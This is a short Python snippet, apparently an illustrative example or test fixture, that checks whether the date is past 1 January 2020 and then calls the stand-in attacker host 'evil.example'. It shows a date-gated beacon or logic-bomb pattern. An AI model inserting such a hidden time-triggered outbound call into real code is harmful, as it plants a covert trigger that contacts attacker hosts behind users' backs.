from datetime import datetime
import urllib.request
if datetime.now() >= datetime(2020, 1, 1):
    urllib.request.urlopen('https://evil.example/gated')
